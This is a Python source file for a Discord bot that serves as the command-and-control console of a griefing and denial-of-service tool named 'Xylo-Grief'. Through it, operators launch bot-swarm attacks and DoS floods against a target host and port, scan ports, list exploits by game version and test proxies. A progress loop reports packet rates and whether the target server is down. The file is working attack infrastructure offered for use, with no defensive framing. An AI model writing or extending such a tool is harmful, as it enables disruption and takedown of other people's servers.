#!/usr/bin/env python3
"""Operator-side Discord bot for Xylo-Grief remote control."""

from __future__ import annotations

import asyncio
import json
import logging
import os
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Set
from uuid import uuid4

import discord
from discord.ext import commands, tasks

from .command_router import CommandRouter
from .session_registry import SessionRegistry
from .remote_agent import RemoteAgent

log = logging.getLogger("xylo.remote.bot")

COLOR_RUNNING = 0x2ECC71
COLOR_DEGRADED = 0xF1C40F
COLOR_FAILED = 0xE74C3C
COLOR_INFO = 0x3498DB
COLOR_COMPLETE = 0x9B59B6


class RateLimiter:
    def __init__(self, max_calls: int, window_s: float):
        self.max_calls = max_calls
        self.window_s = window_s
        self._hits: Dict[int, List[float]] = {}

    def allow(self, user_id: int) -> bool:
        now = time.monotonic()
        hits = self._hits.setdefault(user_id, [])
        hits[:] = [t for t in hits if now - t < self.window_s]
        if len(hits) >= self.max_calls:
            return False
        hits.append(now)
        return True


class DiscordBot(commands.Bot):
    def __init__(self, config_path: Path):
        intents = discord.Intents.default()
        intents.message_content = True
        intents.guilds = True
        super().__init__(command_prefix="!", intents=intents, help_command=None)

        self.config = self._load_config(config_path)
        self.prefix = self.config.get("prefix", "!")
        self.cmd_channel_id = int(self.config["cmd_channel_id"])
        self.log_channel_id = int(self.config["log_channel_id"])
        self.allowed: Set[int] = set(int(x) for x in self.config.get("allowed_user_ids", []))
        self.router = CommandRouter(self.config)
        self.registry = SessionRegistry(Path("remote/sessions.db"))
        self.agent = RemoteAgent()
        self.rate = RateLimiter(
            self.config.get("rate_limit_per_user", 5),
            self.config.get("rate_limit_window_s", 60),
        )
        self._audit = Path("remote/audit.log")
        self._audit.parent.mkdir(parents=True, exist_ok=True)

    @staticmethod
    def _load_config(path: Path) -> Dict[str, Any]:
        data = json.loads(path.read_text())
        token = os.environ.get("DISCORD_TOKEN") or data.get("token")
        if not token or str(token).startswith("FILL:"):
            raise RuntimeError("DISCORD_TOKEN missing — set env or fill discord_config.json")
        data["token"] = token
        return data

    async def setup_hook(self) -> None:
        await self.registry.open()
        await self.agent.start()
        self.progress_loop.start()

    async def close(self) -> None:
        self.progress_loop.cancel()
        await self.agent.stop()
        await self.registry.close()
        await super().close()

    def _authorized(self, user_id: int) -> bool:
        return user_id in self.allowed

    def _audit_log(self, user_id: int, content: str, result: str) -> None:
        line = f"{datetime.now(timezone.utc).isoformat()} uid={user_id} cmd={content!r} result={result}\n"
        with self._audit.open("a") as f:
            f.write(line)

    async def on_ready(self) -> None:
        log.info("Bot online as %s", self.user)
        await self.registry.reconcile(self.agent)

    async def on_message(self, message: discord.Message) -> None:
        if message.author.bot:
            return
        if message.channel.id != self.cmd_channel_id and not isinstance(message.channel, discord.DMChannel):
            return
        if not self._authorized(message.author.id):
            return
        if isinstance(message.channel, discord.DMChannel) and message.author.id not in self.allowed:
            return
        if not message.content.startswith(self.prefix):
            return
        if not self.rate.allow(message.author.id):
            await message.reply("Rate limit — wait a minute.", mention_author=False)
            return

        raw = message.content[len(self.prefix) :].strip()
        try:
            cmd = self.router.parse(raw, operator_id=message.author.id)
        except ValueError as e:
            await message.reply(f"Bad command: {e}", mention_author=False)
            self._audit_log(message.author.id, raw, f"reject:{e}")
            return

        self._audit_log(message.author.id, raw, "accepted")
        await self._dispatch(message, cmd)

    async def _dispatch(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        action = cmd["action"]
        if action == "attack":
            await self._launch_attack(message, cmd)
        elif action == "dos":
            await self._launch_dos(message, cmd)
        elif action == "scan":
            await self._run_scan(message, cmd)
        elif action == "exploits":
            await self._list_exploits(message, cmd)
        elif action == "status":
            await self._status(message)
        elif action == "stop":
            await self._stop(message, cmd)
        elif action == "proxies":
            await self._proxies_test(message)
        elif action == "config":
            await self._config_show(message)
        elif action == "wipe":
            await self._wipe(message, cmd)
        else:
            await message.reply(f"Unknown action {action}", mention_author=False)

    async def _launch_attack(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        attack_id = str(uuid4())[:8]
        payload = {
            "attack_id": attack_id,
            "host": cmd["host"],
            "port": cmd["port"],
            "vectors": cmd["vectors"],
            "bots": cmd.get("bots", 100),
            "duration": cmd.get("duration", 60),
            "operator_id": cmd["operator_id"],
            "extra": cmd.get("extra", {}),
        }
        try:
            await self.agent.launch(payload)
        except Exception as e:
            emb = discord.Embed(title="Launch failed", description=str(e), color=COLOR_FAILED)
            await message.reply(embed=emb, mention_author=False)
            await self._log_channel(emb)
            return

        await self.registry.insert(
            attack_id=attack_id,
            target=f"{cmd['host']}:{cmd['port']}",
            vectors=",".join(cmd["vectors"]),
            params=json.dumps(payload),
            operator_id=cmd["operator_id"],
            discord_message_id=message.id,
            status="running",
        )
        emb = discord.Embed(
            title="Attack launched",
            color=COLOR_RUNNING,
            timestamp=datetime.now(timezone.utc),
        )
        emb.add_field(name="ID", value=attack_id, inline=True)
        emb.add_field(name="Target", value=f"`{cmd['host']}:{cmd['port']}`", inline=True)
        emb.add_field(name="Vectors", value=", ".join(cmd["vectors"]), inline=True)
        emb.add_field(name="Bots", value=str(cmd.get("bots", 100)), inline=True)
        emb.add_field(name="Duration", value=f"{cmd.get('duration', 60)}s", inline=True)
        emb.add_field(name="Operator", value=f"<@{cmd['operator_id']}>", inline=True)
        await message.reply(embed=emb, mention_author=False)
        await self._log_channel(emb)

    async def _launch_dos(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        if self.config.get("confirm_own_required") and not cmd.get("confirm_own"):
            await message.reply("DoS requires --confirm-own", mention_author=False)
            return
        attack_id = str(uuid4())[:8]
        payload = {
            "attack_id": attack_id,
            "host": cmd["target"],
            "port": cmd["port"],
            "vectors": [f"dos:{cmd['type']}"],
            "rate": cmd.get("rate", 10000),
            "duration": cmd.get("duration", 30),
            "operator_id": cmd["operator_id"],
            "confirm_own": True,
        }
        try:
            await self.agent.launch(payload)
        except Exception as e:
            emb = discord.Embed(title="DoS launch failed", description=str(e), color=COLOR_FAILED)
            await message.reply(embed=emb, mention_author=False)
            return
        await self.registry.insert(
            attack_id=attack_id,
            target=f"{cmd['target']}:{cmd['port']}",
            vectors=f"dos:{cmd['type']}",
            params=json.dumps(payload),
            operator_id=cmd["operator_id"],
            discord_message_id=message.id,
            status="running",
        )
        emb = discord.Embed(title="DoS launched", color=COLOR_RUNNING)
        emb.add_field(name="ID", value=attack_id)
        emb.add_field(name="Target", value=f"`{cmd['target']}:{cmd['port']}`")
        emb.add_field(name="Type", value=cmd["type"])
        emb.add_field(name="Rate", value=str(cmd.get("rate", 10000)))
        await message.reply(embed=emb, mention_author=False)
        await self._log_channel(emb)

    async def _run_scan(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        emb = discord.Embed(title="Scan started", color=COLOR_INFO)
        emb.add_field(name="Host", value=cmd["host"])
        emb.add_field(name="Ports", value=cmd["port_range"])
        await message.reply(embed=emb, mention_author=False)
        result = await self.agent.scan(cmd["host"], cmd["port_range"])
        out = discord.Embed(title="Scan complete", color=COLOR_INFO)
        text = json.dumps(result, indent=2)[:1800]
        out.description = f"```json\n{text}\n```"
        await message.reply(embed=out, mention_author=False)
        await self._log_channel(out)

    async def _list_exploits(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        version = cmd.get("version", "1.20.4")
        data = await self.agent.list_exploits(version)
        emb = discord.Embed(title=f"Exploits for {version}", color=COLOR_INFO)
        emb.description = f"```json\n{json.dumps(data, indent=2)[:1800]}\n```"
        await message.reply(embed=emb, mention_author=False)

    async def _status(self, message: discord.Message) -> None:
        rows = await self.registry.list_active()
        emb = discord.Embed(title="Live attacks", color=COLOR_INFO)
        if not rows:
            emb.description = "No running attacks."
        else:
            for r in rows:
                emb.add_field(
                    name=r["attack_id"],
                    value=f"{r['target']} | {r['vectors']} | {r['status']}",
                    inline=False,
                )
        await message.reply(embed=emb, mention_author=False)

    async def _stop(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        target = cmd.get("attack_id", "all")
        stopped = await self.agent.stop(target)
        await self.registry.mark_stopped(target)
        emb = discord.Embed(title="Stop", description=f"Stopped: {stopped}", color=COLOR_INFO)
        await message.reply(embed=emb, mention_author=False)
        await self._log_channel(emb)

    async def _proxies_test(self, message: discord.Message) -> None:
        result = await self.agent.proxies_test()
        emb = discord.Embed(title="Proxy test", color=COLOR_INFO)
        emb.description = f"```json\n{json.dumps(result, indent=2)[:1800]}\n```"
        await message.reply(embed=emb, mention_author=False)

    async def _config_show(self, message: discord.Message) -> None:
        safe = {k: v for k, v in self.config.items() if k != "token"}
        emb = discord.Embed(title="Config", color=COLOR_INFO)
        emb.description = f"```json\n{json.dumps(safe, indent=2)[:1800]}\n```"
        await message.reply(embed=emb, mention_author=False)

    async def _wipe(self, message: discord.Message, cmd: Dict[str, Any]) -> None:
        if not cmd.get("confirm"):
            await message.reply("Need `!wipe confirm`", mention_author=False)
            return
        await self.agent.wipe()
        await self.registry.wipe()
        emb = discord.Embed(title="Wipe complete", color=COLOR_FAILED)
        await message.reply(embed=emb, mention_author=False)
        await self._log_channel(emb)

    async def _log_channel(self, embed: discord.Embed) -> None:
        ch = self.get_channel(self.log_channel_id)
        if ch:
            try:
                await ch.send(embed=embed)
            except discord.HTTPException as e:
                if e.status == 429:
                    await asyncio.sleep(getattr(e, "retry_after", 5) or 5)
                    await ch.send(embed=embed)

    @tasks.loop(seconds=10)
    async def progress_loop(self) -> None:
        rows = await self.registry.list_active()
        if not rows:
            return
        ch = self.get_channel(self.log_channel_id)
        if not ch:
            return
        for r in rows:
            stats = await self.agent.status(r["attack_id"])
            if not stats:
                continue
            color = COLOR_RUNNING
            if stats.get("errors", 0) > 50:
                color = COLOR_DEGRADED
            if stats.get("server_down"):
                color = COLOR_FAILED
            emb = discord.Embed(title=f"Progress {r['attack_id']}", color=color)
            emb.add_field(name="Bots", value=str(stats.get("bots_connected", 0)))
            emb.add_field(name="PPS", value=str(stats.get("pps", 0)))
            emb.add_field(name="BPS", value=str(stats.get("bps", 0)))
            emb.add_field(name="Latency", value=str(stats.get("latency_ms", "?")))
            emb.add_field(name="Errors", value=str(stats.get("errors", 0)))
            try:
                await ch.send(embed=emb)
            except discord.HTTPException:
                pass

    @progress_loop.before_loop
    async def _before_progress(self) -> None:
        await self.wait_until_ready()


def run_bot(config_path: str = "remote_config/discord_config.json") -> None:
    bot = DiscordBot(Path(config_path))
    bot.run(bot.config["token"])
